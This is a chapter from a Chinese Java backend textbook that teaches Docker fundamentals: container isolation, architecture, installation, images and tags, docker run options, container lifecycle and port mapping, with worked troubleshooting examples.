Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**开发者思维** **什么时候不需要 Docker**

Docker 不是越多越好。一个只在自己电脑上运行的练习程序、一个桌面工具，用 Docker 反而增加了复

杂度。数据库能不能放进容器也要分场景：本地开发和测试环境非常适合；生产环境的核心数据库，很 多团队更愿意使用云厂商的托管数据库（RDS 一类），因为备份、高可用、性能调优都有现成方案。判 断标准是：**环境一致性和交付效率的收益，是否超过了多学一层技术、多一层排查成本的代价**。对后端 工程师来说，“用 Docker 启动开发依赖”和“把自己的服务打成镜像”几乎已经是必备技能。

### 51.2 容器与虚拟机；Docker 架构 MUST KNOW

### 51.2.1 容器 vs 虚拟机

“隔离”并不是 Docker 发明的。更早的方案是**虚拟机（Virtual Machine，VM）**：用**虚拟机监视器**

**（Hypervisor）**把一台物理机虚拟成多台“电脑”，每台都安装一个完整的**客户机操作系统（Guest**

| **OS）**。两种方案的层次对比如下，第一张是虚拟机： |  |
| --- | --- |
| **应用 A、应用 B** | 每个应用连同依赖运行在各自的虚拟机里 |
| **宿主机操作系统与硬件** | 物理服务器 |
| 第二张是容器： |  |
| **容器引擎 Docker Engine** | 创建和运行容器，管理镜像、网络与存储 |

所有容器共享同一个内核，用 namespace 和 cgroup 隔离与限制资 **宿主机 Linux 内核**

源

**硬件** 物理服务器或云主机

区别的关键在于**内核**：每台虚拟机都有自己的内核，要“开机”；容器没有自己的内核，它只是宿主机上一个 被隔离的进程，“启动”就是创建进程。

| **对比项** | **虚拟机** | **容器** |
| --- | --- | --- |
| 隔离单位 | 一整台机器（独立内核） | 一个进程（共享宿主机内核） |
| 启动速度 | 几十秒到几分钟 | 一般在秒级 |
| 体积 | GB 级 | MB 级到几百 MB |

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

| **对比项** | **虚拟机** | **容器** |
| --- | --- | --- |
| 隔离强度 | 强（硬件级虚拟化） | 较弱（内核漏洞可能波及所有容器） |
| 适用场景 | 运行不同的操作系统、强隔离的多租户 | 打包与交付应用、微服务、CI 环境 |

两者并不互斥：云服务器本身就是虚拟机，我们在虚拟机里再运行容器。你在 Windows 和 macOS 上用的 Docker Desktop 也是这样——Linux 容器需要 Linux 内核，所以 Docker Desktop 先启动一个轻量级的 Linux 虚拟机（Windows 上由 WSL 2 提供），容器运行在这台虚拟机里。

**深入原理** **容器靠什么实现隔离 ADVANCED** 容器的隔离来自 Linux 内核的两项功能：

- **命名空间（Namespace）**：让进程只能“看见”属于自己的那一份资源。PID 命名空间让容器里的 第一个进程看到自己的 PID 是 1；网络命名空间让容器有独立的网卡、IP 和端口表（所以两个容器 都能监听 8080）；挂载命名空间让容器看到的根目录 / 是镜像里的文件系统；还有 UTS（主机 名）、IPC、用户等命名空间。
- **控制组（Control Group，cgroup）**：限制进程能使用多少资源，例如最多 1 GB 内存、最多 2 个 CPU。超过内存上限时，内核的 OOM Killer 会杀掉容器里的进程（51.14 节的退出码 137）。

所以“容器”不是一个新的内核对象，而是“一组命名空间 + 一组 cgroup 限制 + 一个镜像提供的根文 件系统”的组合。Docker 把这些繁琐的内核调用封装成了一条 `docker run` 。镜像格式和运行时接口由 开放容器计划（Open Container Initiative，OCI）标准化，所以 Docker 构建的镜像也能被 Podman、containerd、Kubernetes 直接使用。

### 51.2.2 Docker 架构：Client、Daemon、Image、Container、Registry

你在终端输入的 `docker` 只是一个客户端，真正干活的是后台的守护进程。整体结构如下：

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

Docker 客户端 docker 命令

REST API

Docker 守护进程 dockerd

pull 拉取 / push 推送

containerd 镜像仓库 Registry 本地镜像 管理容器生命周期 Docker Hub、GHCR、ACR mysql:8.4、minimall:local

runc 按 OCI 规范创建容器进程

容器 mysql 容器 app

- **客户端（Client）**： `docker` 命令行工具。它把你的命令转换成对守护进程的 REST API 调用，Linux 上通 过 Unix 套接字 `/var/run/docker.sock` ，Windows 上通过命名管道。客户端和守护进程可以不在同一台 机器上。
- **守护进程（Daemon）**： `dockerd` ，负责构建镜像、管理网络和存储，并把创建、启动容器的工作交给 **containerd**，containerd 再调用 **runc** 真正创建出隔离的进程。
- **镜像（Image）**：只读的模板，包含文件系统和启动元数据（51.4 节）。
- **容器（Container）**：镜像运行起来的实例。一个镜像可以启动任意多个容器，就像一个类可以创建多个 对象（51.5 节）。
- **镜像仓库（Registry）**：存放和分发镜像的服务。Docker Hub 是默认的公共仓库， `mysql` 、 `redis` 、 `eclipse-temurin` 等**官方镜像（Official Images）**都在那里；GitHub 的 GHCR、阿里云的 ACR 是另外 的选择（51.11 节）。

**警告** **能访问 Docker 守护进程，就相当于拥有 root 权限** 守护进程以 root 身份运行，能访问 `/var/run/docker.sock` 的人可以启动一个挂载了宿主机根目录的容 器，进而读写宿主机上的任何文件。因此：Linux 上把用户加入 `docker` 组等同于给他 root 权限，只加 入信任的人；绝对不要把 `docker.sock` 挂载进来源不明的容器；也不要把守护进程的 TCP 端口不加 TLS 地暴露到网络上。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 51.3 安装 Docker MUST KNOW

## 51.3.1 Windows：Docker Desktop + WSL 2

### 按 Docker 官方文档，Windows 上使用 WSL 2 后端需要：Windows 11 23H2（内部版本 22631）及以 上，或 Windows 10 22H2（内部版本 19045）；WSL 2.1.5 或更高版本；在 BIOS/UEFI 中开启硬件虚拟 化；建议 8 GB 以上内存。步骤如下：

1. 以管理员身份打开 PowerShell，安装或更新 WSL（第 50 章的 Linux 环境也用它），按提示重启电脑：

**PowerShell**

```
wsl --installwsl --update
```

`wsl --version` _# 能显示版本号，说明不是系统自带的旧版_`  WSL `

2. 从 Docker 官网下载 `Docker Desktop Installer.exe` 并运行，在配置页勾选 **Use WSL 2 instead of**

### Hyper-V。

3. 安装完成后手动启动 Docker Desktop，接受服务协议。等左下角显示引擎正在运行，就可以在

### PowerShell 中使用 `docker` 命令了。

### Docker Desktop 对个人、教育、非商业开源项目和小企业（员工少于 250 人且年收入低于 1000 万美元） 免费，更大的企业商用需要付费订阅。macOS 用户同样安装 Docker Desktop，注意 Apple 芯片的 Mac 是 arm64 架构（51.14 节的 `exec format error` 与此有关）。

## 51.3.2 Linux：Docker Engine

### 服务器上不需要图形界面，直接安装 Docker Engine。以 Ubuntu 为例，官方推荐通过 Docker 的 apt 仓库 安装（ `apt` 与 `systemctl` 的用法见第 50 章；仓库配置的细节偶尔会调整，以官方文档“Install Docker Engine on Ubuntu”为准）：

**Shell**

` # 1.  `_添加_`  Docker  `_官方的_`  GPG  `_公钥_ `sudo apt update`

```
sudo apt install ca-certificates curl
sudo install -m 0755 -d /etc/apt/keyrings
sudo curl -fsSL https://download.docker.com/linux/ubuntu/gpg -o /etc/apt/keyrings/docker.ascsudo chmod a+r /etc/apt/keyrings/docker.asc
```

` # 2.  `_添加_`  Docker  `_的_`  apt  `_仓库（_` deb822  `_格式）_ `sudo` `tee /etc/apt/sources.list.d/docker.sources <<EOF`

```
Types: deb
URIs: https://download.docker.com/linux/ubuntu
Suites: $(. /etc/os-release && echo "${UBUNTU_CODENAME:-$VERSION_CODENAME}")Components: stable
Architectures: $(dpkg --print-architecture)Signed-By: /etc/apt/keyrings/docker.asc
EOF
sudo apt update
```

` # 3.  `_安装引擎、命令行、_` Buildx  `_与_`  Compose  `_插件_ `sudo apt install docker-ce docker-ce-cli containerd.io docker-buildx-plugin \`

```
  docker-compose-plugin
```

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

_# 4. 验证，并设置开机自启_ sudo docker run hello-world

sudo systemctl enable docker.service containerd.service

### docker-compose-plugin 提供的是 docker compose 子命令（中间是空格）。早年用 Python 编写的独立命令 docker-compose （中间是连字符）已经停止维护，不要再安装它。

### 安装后执行 docker 命令需要 sudo 。想让普通用户直接使用，可以执行 sudo usermod -aG docker $USER ， 然后重新登录（或执行 newgrp docker ）。51.2.2 节的警告说明了这样做的代价： docker 组等同于 root。

## 51.3.3 验证：docker version 与 docker info

**Shell**

docker version

### 示例输出（Windows 上的 Docker Desktop，节选，版本号以你的安装为准）：

Client: Version: 29.9.2

 OS/Arch: windows/amd64 Context: desktop-linux

 ...

Server: Docker Desktop ... Engine:

 Version: 29.9.2 OS/Arch: linux/amd64

 ... containerd:

 ... runc:

 ...

输出分成 **Client** 和 **Server** 两段，正好对应 51.2.2 节的架构图。注意两个 OS/Arch ：客户端是 windows/amd64 ，服务端却是 linux/amd64 ——守护进程运行在 WSL 2 的 Linux 里。如果 Server 段变成一 条错误（Linux 上是 Cannot connect to the Docker daemon ... Is the docker daemon running? ， Windows 上通常是 error during connect 加上一个命名管道的路径），说明客户端正常但守护进程没有运 行：Windows 上启动 Docker Desktop，Linux 上执行 sudo systemctl start docker 。 docker info 显示守护进程的详细状态，示例输出（节选）：

Server: Containers: 0

 Running: 0 Paused: 0

 Stopped: 0 Images: 0

 Server Version: 29.9.2 Storage Driver: overlayfs

 driver-type: io.containerd.snapshotter.v1 Cgroup Version: 2

 Operating System: Docker Desktop Architecture: x86\_64

 CPUs: 8

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose `  Total Memory: 7.6GiB `

```
 Docker Root Dir: /var/lib/docker
```

常看的几项： `Storage Driver` （镜像分层的存储方式，51.4 节）； `CPUs` 与 `Total Memory` （Docker 能使用 的资源，Docker Desktop 默认只拿到宿主机的一部分内存，容器总被杀掉时先看这里）； `Docker Root Dir` （镜像、容器、数据卷的存放位置）。最后用官方的测试镜像跑一次：

**Shell**

```
docker run hello-world
```

看到以 `Hello from Docker!` 开头的说明文字，就证明“客户端 → 守护进程 → 拉取镜像 → 创建并运行容 器”整条链路都是通的。

### 51.3.4 国内镜像加速

默认从 Docker Hub 拉取镜像，国内网络下可能很慢甚至超时。常见的解决办法是配置**镜像加速器** **（Registry Mirror）**：修改守护进程的配置文件，Linux 上是 `/etc/docker/daemon.json` ，Docker Desktop 在 **Settings → Docker Engine** 中直接编辑同样的 JSON：

**JSON**

{ `"registry-mirrors": ["https://<`你的加速地址`>"`\]

```
}
```

Linux 上保存后执行 `sudo systemctl restart docker` ，再用 `docker info` 查看末尾的 `Registry Mirrors` 是 否生效；Docker Desktop 点击 **Apply & restart**。

**重要说明** **加速地址会变化，以服务商当前说明为准** 2024 年以来，不少公共加速服务已经停止对外提供，网上旧文章里的地址很多已经失效。比较稳妥的做 法有三种：使用云厂商控制台为你的账号分配的加速地址（通常限制在该厂商的云服务器上使用）；把 常用的基础镜像推送到自己的私有仓库（如阿里云 ACR，51.11 节），从私有仓库拉取；在公司内部搭 建镜像代理。另外，Docker Hub 对匿名拉取有频率限制， `docker login` 登录后额度更高，具体额度以 官方说明为准。

### 51.4 镜像 Image MUST KNOW

### 51.4.1 分层与联合文件系统

镜像不是一个大文件，而是由多个**层（Layer）**叠成的。以本章最终构建的 MiniMall 镜像为例：

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

每个容器独有；运行时新增或修改的文件都写在这里，删除容器就消 **容器可写层**

失

**应用层 /app/app.jar** 约 40 MB，每次发布都会变化

**用户层 groupadd、**

创建 minimall 用户，只有几 KB

**useradd**

**JRE 层** eclipse-temurin:21-jre 提供的 Java 运行时

**基础层 Ubuntu** 操作系统的用户空间文件：/bin、/lib、/etc

每一层只记录相对于下一层的**文件变化**，并用内容的 SHA-256 摘要标识。运行容器时，**联合文件系统**

**（Union File System）**（现在默认是 Linux 的 overlayfs）把这些只读层叠加成一个完整的目录树，再在最 上面加一个薄薄的**可写层**。容器修改一个来自下层的文件时，先把它复制到可写层再修改，这叫**写时复制** **（Copy-on-Write）**。分层带来三个直接的好处：

- **共享**：本机上十个镜像都基于 `eclipse-temurin:21-jre` ，JRE 层在磁盘上只存一份。
- **增量传输**：发布新版本时，只有变化了的应用层需要推送和拉取，几百 MB 的基础层早已存在。
- **构建缓存**：没有变化的层直接复用，构建快得多（51.9.3 节）。

### 51.4.2 镜像名、tag 与 digest

一个完整的镜像引用由几部分组成：

\[仓库地址`/][`命名空间`/]`镜像名`[:`标签\] 或 \[仓库地址`/][`命名空间`/]`镜像名`@sha256:`摘要

`mysql:8.4` 是简写，完整写法是 `docker.io/library/mysql:8.4` ：仓库地址默认是 Docker Hub （ `docker.io` ），官方镜像的命名空间是 `library` 。

- **标签（Tag）**：人类可读的版本标记，例如 `8.4` 、 `7.4` 、 `4.1-management` 。标签是**可移动的指针**：维护者

发布 8.4 的补丁版本后，会让 `mysql:8.4` 指向新镜像。不写标签时默认是 `latest` 。

- **摘要（Digest）**：镜像内容的 SHA-256 值，形如 `sha256:6c2b...` 。内容不变，摘要就不变； `mysql:8.4@sha256:...` 无论何时拉取，得到的都是同一个镜像。

现在的官方镜像大多是**多架构镜像**：一个标签背后是一份清单列表，里面分别列出 `linux/amd64` 、 `linux/arm64` 等平台的镜像。笔者查询 Docker Hub 时， `eclipse-temurin:21-jre` 的 amd64 版本压缩后约 115 MB，arm64 版本约 113 MB。 `docker pull` 会自动选择与守护进程相同架构的那一份。

### 51.4.3 pull、images、rmi

**Shell**

` docker pull mysql:8.4              `_# 从仓库拉取镜像_ ` docker images                      `_# 列出本地镜像，等价于_`  docker image ls `

` docker image ls --digests          `_# 同时显示摘要_ ` docker image history mysql:8.4     `_# 查看镜像由哪些层组成、每层由哪条指令产生_

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose docker rmi redis:7.4 _# 删除镜像，等价于 docker image rm_

docker image prune _# 删除悬空镜像（没有任何标签指向的旧镜像）_

docker pull 的示例输出（层的 ID 与数量随版本不同）：

8.4: Pulling from library/mysql ...（每一层一行，下载完显示 Pull complete）

Digest: sha256:... Status: Downloaded newer image for mysql:8.4

docker.io/library/mysql:8.4

从 Docker Engine 29 开始， docker images 默认使用新的折叠视图，示例输出（ID 与大小以你的环境为 准）：

IMAGE ID DISK USAGE CONTENT SIZE EXTRA eclipse-temurin:21-jre 3f1b2c4d5e6a 412MB 115MB

mysql:8.4 9a8b7c6d5e4f 1.04GB 238MB U rabbitmq:4.1-management 1c2d3e4f5a6b 402MB 117MB U

redis:7.4 5d4c3b2a1f0e 164MB 43.6MB U

CONTENT SIZE 是压缩后的内容大小（拉取时下载的量）， DISK USAGE 是在本机实际占用的磁盘空间（包括 解压后的层）， EXTRA 列的 U 表示该镜像正被容器使用（In Use）。加上 --format 、 --digests 、 --no- trunc 或 -q 时，会改用旧版的表格格式（ -q 只输出镜像 ID），列为 REPOSITORY 、 TAG 、 IMAGE ID 、 CREATED 、 SIZE （ --digests 时多一列 DIGEST ），旧资料里看到的就是这种格式。

**常见错误** **删除镜像时提示它正被容器使用** **错误写法**： docker rmi mysql:8.4 。

**后果**：如果还有容器（哪怕是已经停止的）基于这个镜像，删除会被拒绝，错误信息中带有 conflict 字样和正在使用它的容器 ID。

**正确做法**：先用 docker ps -a 找到这些容器，确认不再需要后用 docker rm 删除容器，再删除镜像。 不要习惯性地加 -f 强制删除，先弄清楚是谁在用它。

### 51.4.4 固定版本 tag，不用 latest

latest 只是“不写标签时的默认标签名”，并不保证是最新的稳定版，更不保证明天和今天是同一个镜像。 笔者写作时查询 Docker Hub： mysql:latest 已经指向 26.10 创新版， redis:latest 指向 8.x 系列，而本 书使用的是 MySQL 8.4 LTS 和 Redis 7.4。假如 compose.yaml 写的是 mysql:latest ，某天重新拉取后，主 版本就悄悄变了。

本书统一使用 mysql:8.4 、 redis:7.4 、 rabbitmq:4.1-management 、 eclipse-temurin:21-jre 、 maven:3.9- eclipse-temurin-21 这类**锁定到次版本**的标签：既能自动获得同一系列的补丁版本（安全修复），又不会跨 越大版本。

**开发者思维** **标签锁到哪一级** 锁定越精确，可重复性越强，但升级越需要人工介入：

mysql:8.4 ：自动获得 8.4.x 的补丁。适合本地开发、测试环境，也是本书的选择。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

- `mysql:8.4.13` ：锁定到补丁版本，同一个标签几乎不再变化（官方偶尔会因基础系统的安全更新重 新构建）。
- `mysql:8.4@sha256:...` ：锁定到唯一的内容。适合对可重复性要求极高的生产发布，通常配合依赖

### 更新工具（如第 53 章的 Dependabot）定期提交升级。

### 没有哪一种绝对正确，关键是主动选择，而不是在 `latest` 上碰运气。自己发布的应用镜像则应当每次

### 使用新的版本号，永远不要覆盖已经发布的标签（51.11 节）。

### 51.5 容器 Container MUST KNOW

## 51.5.1 docker run 与常用参数

### 第 20 章曾经照着做过一条命令，现在把它补充完整，逐项看懂：

**Shell**

```
docker run -d --name minimall-mysql \  -p 127.0.0.1:3306:3306 \
  -e MYSQL_ROOT_PASSWORD=root123 \  -e MYSQL_DATABASE=minimall \
  -e MYSQL_USER=minimall \
  -e MYSQL_PASSWORD=minimall123 \
  -v minimall-mysql-data:/var/lib/mysql \  --restart unless-stopped \
  mysql:8.4
```

### （PowerShell 的续行符是反引号，或者把整条命令写成一行。） `docker run` 背后依次发生了这些事：

### docker run

客户端把请求发给守护进程

### 本地查找镜像 mysql:8.4

找不到就自动 docker pull

### 创建容器

在镜像之上加可写层，准备网络、端口映射和数据卷

### 启动主进程

执行镜像的 ENTRYPOINT / CMD，这个进程在容器里的 PID 是 1

### 运行中

-d 时命令立即返回容器 ID，否则日志直接输出到当前终端

| **参数** | **含义** | **本例中的作用** |
| --- | --- | --- |
| `-d` （ `--detach` ） | 后台运行 | 命令立即返回，容器在后台继续运行 |
| `--name` | 容器名 | 以后用名字代替随机 ID 管理它；名字不能重复 |

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

| **参数** | **含义** | **本例中的作用** |
| --- | --- | --- |
| ` -p  `宿主机:容器 | 端口映射（51.6 节） | 只在本机回环地址的 3306 上提供 MySQL |
| ` -e  `名=值 | 设置环境变量 | MySQL 镜像约定的初始化参数 |
| ` -v  `来源:容器路径 | 挂载数据卷（51.7 节） | 数据库文件放进命名卷，删除容器也不丢 |
| `--restart` | 重启策略 | 进程退出或 Docker 重启后自动拉起，手动 stop 的除外 |
| `--network` | 加入指定网络（51.8 节） | 本例未写，使用默认网络 |
| `--rm` | 退出后自动删除容器 | 适合一次性任务，不能与 `--restart` 同时使用 |
| `-it` | 交互式终端 | `-i` 保持标准输入打开， `-t` 分配伪终端 |
| `-m` （ `--memory` ） | 内存上限 | 超过上限，进程会被内核杀掉（51.14 节） |

### 重启策略有四种： `no` （默认，不自动重启）； `on-failure[:`最多次数\] （只有退出码非 0 才重启）； `always`

（总是重启，手动停止后会在 Docker 守护进程重启时再次拉起）； `unless-stopped` （与 `always` 类似，但 手动停止过的容器在守护进程重启后也不会被拉起）。本地开发的中间件用 `unless-stopped` 最省心。 `--rm` 适合“跑一下就走”的命令。例如不安装 JDK，直接用镜像查看它带的 Java 版本，容器执行完 `java -` `version` 就退出并被删除：

**Shell**

```
docker run --rm eclipse-temurin:21-jre java -version
```

### 最后的 `java -version` 替换了镜像默认的启动命令（51.9.2 节）。这个技巧也常用来临时运行某个版本的工 具，例如 `docker run --rm -it mysql:8.4 mysql --version` 。

### 51.5.2 管理容器：ps、stop、start、restart、rm

**Shell**

` docker ps                           `_# 正在运行的容器_ ` docker ps -a                        `_# 包括已经停止的容器_

` docker stop minimall-mysql          `_# 优雅停止：先发_`  SIGTERM `_，默认等_`  10  `_秒，仍未退出再发_`  SIGKILL ` ` docker start minimall-mysql         `_# 启动已停止的容器（配置、数据都还在）_

` docker restart minimall-mysql       `_# 先_`  stop  `_再_`  start ` ` docker rm minimall-mysql            `_# 删除已停止的容器_

` docker rm -f minimall-mysql         `_# 强制删除正在运行的容器（直接杀进程）_

### `docker ps` 的默认输出列很多，日常可以用 `--format` 只看关心的列。示例输出：

**Shell**

```
docker ps -a --format "table {{.Names}}\t{{.Image}}\t{{.Status}}\t{{.Ports}}"
NAMES            IMAGE         STATUS                     PORTS
minimall-mysql   mysql:8.4     Up 2 minutes               127.0.0.1:3306->3306/tcp, 33060/tcpredis            redis:7.4     Exited (0) 3 hours ago
```

### `STATUS` 是排查时最先看的一列： `Up 2 minutes` 表示运行中；配置了健康检查时会显示 `Up 2 minutes`

### `(healthy)` 或 `(unhealthy)` ； `Exited (0)` 表示主进程以退出码 0 结束，括号里的数字是排查容器退出原因的 关键线索（51.14 节）。 `PORTS` 中的 `33060/tcp` 是镜像声明了但没有映射到宿主机的端口（MySQL X Protocol）。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 通俗理解 镜像是类，容器是对象

### docker run 就像 new ：同一个镜像（类）可以创建很多个容器（对象），每个容器有自己的状态（可

### 写层里的文件、环境变量、端口）。 docker stop 像让对象“休眠”，状态都在； docker rm 才是把对 象销毁。不过类比有边界：容器是一个真实运行的操作系统进程，而不是 JVM 堆里的一块内存。

## 51.5.3 看日志与进入容器：logs、exec

### 容器把主进程写到标准输出（stdout）和标准错误（stderr）的内容收集为日志：

**Shell**

docker logs minimall-mysql _# 全部日志_ docker logs -f --tail 100 minimall-mysql _# 最后 100 行并持续跟踪，Ctrl+C 只退出跟踪_ docker logs --since 10m -t minimall-mysql _# 最近 10 分钟，每行带上时间戳_

### MySQL 容器启动完成时，日志最后会出现类似下面这一行（示例输出，长行按页面宽度折行）：

... \[System\] \[MY-010931\] \[Server\] /usr/sbin/mysqld: ready for connections. Version: '8.4.13' socket: '/var/run/mysqld/mysqld.sock' port: 3306 MySQL Community Server - GPL.

### docker exec 在正在运行的容器里再启动一个进程，用来检查和调试：

**Shell**

docker exec -it minimall-mysql mysql -uminimall -p minimall _# 在容器里用 MySQL 客户端登录_ docker exec -it minimall-mysql bash _# 打开一个交互式 shell_

docker exec minimall-mysql ls /var/lib/mysql _# 不进入容器，直接执行一条命令_

### 进入 shell 后输入 exit 只会结束这个 shell，不会停止容器——容器的生死只取决于它的主进程。有些精简 镜像（例如基于 Alpine 的镜像）没有 bash ，用 sh 代替。

### 常见错误 进入容器修改配置，以为改好了

### 错误写法： docker exec -it minimall-mysql bash ，进去后用 vi 修改配置文件或安装软件，然后在文

### 档里写“已在容器中调整”。

### 后果：这些修改只存在于这个容器的可写层。下次 docker rm 后重建（升级镜像、换参数、Compose 重新创建）时修改全部消失，而且没有任何人知道曾经改过什么。

### 正确做法：把容器当作不可变的——配置通过环境变量、挂载的配置文件或重新构建镜像来改变，并写 进 Dockerfile 或 compose.yaml ，跟代码一起纳入版本管理。 docker exec 只用来查看和临时排查。

## 51.5.4 inspect 与容器生命周期

### docker inspect 输出容器的全部配置与状态（一个很长的 JSON）。用 -f （ --format ）配合 Go 模板，可 以只取出关心的字段：

**Shell**

docker inspect -f '{{.State.Status}} {{.State.ExitCode}}' minimall-mysql docker inspect -f '{{json .Mounts}}' minimall-mysql _# 挂载了哪些卷_

docker inspect -f '{{.RestartCount}}' minimall-mysql _# 被重启策略拉起过几次_ docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}' minimall-mysql

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

容器从创建到删除会经过下面这些状态， `docker ps` 的 `STATUS` 列和 `.State.Status` 字段显示的就是它们：

docker create

已创建 created

docker start

运行中 running

主进程结束 / docker stop / docker start 或重启策略 docker pause docker unpause

docker kill

已暂停 paused 已退出 exited

docker rm

`docker run` 等于 `docker create` + `docker start` 。理解生命周期的关键只有一句话：**容器的生命 = 1 号进**

**程的生命**。1 号进程结束（无论正常结束、崩溃还是被杀），容器就进入 `exited` ；只要还没有 `docker rm` ， 容器的配置和可写层都保留着，可以再次 `start` 。

**调试训练** **容器一启动就退出**

**现象（Symptom）**：想先拉起一个 Java 运行环境看看，执行 `docker run -d --name jre eclipse-` `temurin:21-jre` ，返回了容器 ID，但 `docker ps` 里看不到它。

**错误信息（Error Message）**：没有任何报错。 `docker ps -a` 显示（示例输出）：

```
NAMES   IMAGE                    STATUS
jre     eclipse-temurin:21-jre   Exited (0) 5 seconds ago
```

**可能原因（Possible Causes）**：1. 主进程本来就是一个很快执行完的命令；2. 主进程启动时出错退出 （退出码通常非 0）；3. 主进程被系统杀死（退出码 137）。

**排查过程（Investigation）**：1. 先看退出码： `Exited (0)` 说明是**正常结束**而不是崩溃。2. 再看日志：

`docker logs jre` 没有任何输出。3. 查看镜像的启动命令： `docker inspect -f` `'{{.Config.Entrypoint}} {{.Config.Cmd}}' jre` ，入口是一个处理证书的脚本，后面没有任何要执行的 命令。

**根本原因（Root Cause）**： `eclipse-temurin:21-jre` 是一个**基础镜像**，只提供 Java 运行时，没有“要 运行哪个程序”。入口脚本做完初始化、发现没有命令可执行就结束了，1 号进程结束，容器随之退 出。容器不是虚拟机，它不会“开着机等你”。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**修复（Fix）**：给它一个持续运行的主进程。临时调试可以运行一个交互式 shell：

**Shell**

```
docker run -it --rm eclipse-temurin:21-jre bash
```

真正运行应用时，在 Dockerfile 中用 `ENTRYPOINT ["java", "-jar", "/app/app.jar"]` 指定主进程

（51.10 节）。

**预防（Prevention）**：容器退出时按“退出码 → `docker logs` → `docker inspect` 看启动命令”三步 排查；记住基础镜像通常只是“地基”，需要你在它上面告诉容器要运行什么。

### 51.6 端口映射与“容器里的 localhost” MUST KNOW

每个容器有自己的网络命名空间，也就有自己独立的一套端口。容器里的 Tomcat 监听 8080，只是监听**容器** **自己的** 8080；宿主机上的浏览器想访问它，需要**端口映射（Port Mapping）**，格式是 ` -p  `宿主机端口:容器 端口 ：

**Shell**

` docker run -d -p 8080:8080 minimall:1.0.0               `_# 宿主机_`  8080 →  `_容器_`  8080 ` ` docker run -d -p 18080:8080 minimall:1.0.0              `_# 宿主机_`  18080 →  `_容器_`  8080 `_，再起一个实例_ ` docker run -d -p 127.0.0.1:3306:3306 mysql:8.4 ...      `_# 只绑定本机回环地址_

一张图看清宿主机、端口映射与容器网络之间的关系：

浏览器或 Postman localhost:8080

宿主机端口 8080

宿主机 Docker 端口转发

转发到容器端口 8080

| 本机的 MySQL 客户端 | app 容器 |
| ---: | --- |
| 127.0.0.1:3306 | Tomcat 监听 0.0.0.0:8080 |
|  | mysql:3306 localhost:3306 |
| -p 127.0.0.1:3306:3306 | 同一网络内直接访问 指向 app 容器自己 |

同一网络内直接访问 指向 app 容器自己

mysql 容器 Connection refused

监听 3306

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

这张图里有三个要点：

1. **冒号左边是宿主机，右边是容器**。多个容器可以都监听容器内的 8080，但映射到宿主机时必须用不同的 端口。
2. **只写端口不写 IP 时，绑定的是宿主机所有网卡（** `0.0.0.0` **）**，局域网甚至公网都能访问。Docker 官方文 档特别提醒，这样发布的端口会绕过宿主机的防火墙规则（例如 Ubuntu 的 ufw）。数据库、Redis 这类 服务在开发机上应当写成 `127.0.0.1:3306:3306` ，在服务器上干脆不映射。
3. **容器里的** `localhost` **是容器自己**。第 2 章说过“localhost 的含义取决于谁在解析它”：在 app 容器里 连接 `localhost:3306` ，找的是 app 容器自己的 3306，那里什么都没有，于是 `Connection refused` 。容 器之间通信应该用对方的**容器名或服务名**（51.8 节），而且走的是容器网络，根本不需要 `-p` 。

反过来，程序在容器里必须监听 `0.0.0.0` （所有网卡），而不是 `127.0.0.1` ，否则端口映射转发进来的连接 到达容器网卡时没有人接收（第 2 章）。Spring Boot 默认监听所有网卡，不用改；自己写的服务或某些工 具默认只监听回环地址，要特别注意。

如果容器里的程序确实要访问**宿主机上**的服务（例如宿主机上调试中的一个接口），Docker Desktop 提供了 一个特殊的主机名 `host.docker.internal` ；Linux 上需要在 `docker run` 时加 `--add-` `host=host.docker.internal:host-gateway` 才能使用它。

镜像里的 `EXPOSE 8080` 只是一份“说明书”，声明这个镜像打算监听哪个端口，**并不会**真的把端口映射到宿 主机；真正发布端口靠 `-p` （ `-P` 则把所有 `EXPOSE` 的端口映射到宿主机的随机端口）。

**调试训练** **port is already allocated** **现象（Symptom）**：执行 51.5.1 节的命令启动 MySQL，容器创建出来却没有运行起来。 **错误信息（Error Message）**（示例输出，中间省略了 endpoint 的 ID）：

```
docker: Error response from daemon: ... driver failed programming external connectivityon endpoint minimall-mysql (...): Bind for 127.0.0.1:3306 failed: port is already allocated
```

Windows 上的 Docker Desktop 常见的是另一种写法： `Ports are not available: exposing port TCP` `127.0.0.1:3306 -> ...: listen tcp 127.0.0.1:3306: bind: Only one usage of each socket address... is normally permitted.`

**可能原因（Possible Causes）**：1. 另一个容器已经映射了宿主机的 3306（例如另一个项目的数据库容 器还在运行）；2. 宿主机上安装的 MySQL 服务正在监听 3306；3. 其他程序占用了这个端口。 **排查过程（Investigation）**：1. `docker ps --filter publish=3306` 看是不是自己的旧容器。2. 不是容 器的话查宿主机进程：Windows 上 `netstat -ano | findstr :3306` ，最后一列是 PID，再用 `tasklist` ` /FI "PID eq  `进程号" 看是什么程序；Linux 上 `sudo ss -ltnp | grep 3306` （第 50 章）。 **根本原因（Root Cause）**：一个地址上的一个端口同一时间只能被一个进程监听。Docker 要在宿主机 上为端口映射占用 3306，而这个端口已经有主人了。

**修复（Fix）**：旧容器不需要了就停掉它；宿主机的 MySQL 必须保留时，给容器换一个宿主机端口，应 用连接时也改用这个端口：

**Shell** ` docker rm minimall-mysql                                `_# 删除创建失败的容器_

```
docker run -d --name minimall-mysql -p 127.0.0.1:3307:3306 ... mysql:8.4
```

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**预防（Prevention）**：本机只保留一套开发用的中间件（建议全部交给 51.13 节的 Compose 管 理）；冒号右边的容器端口永远不用改，冲突时只改左边。

### 51.7 数据卷 Volume MUST KNOW

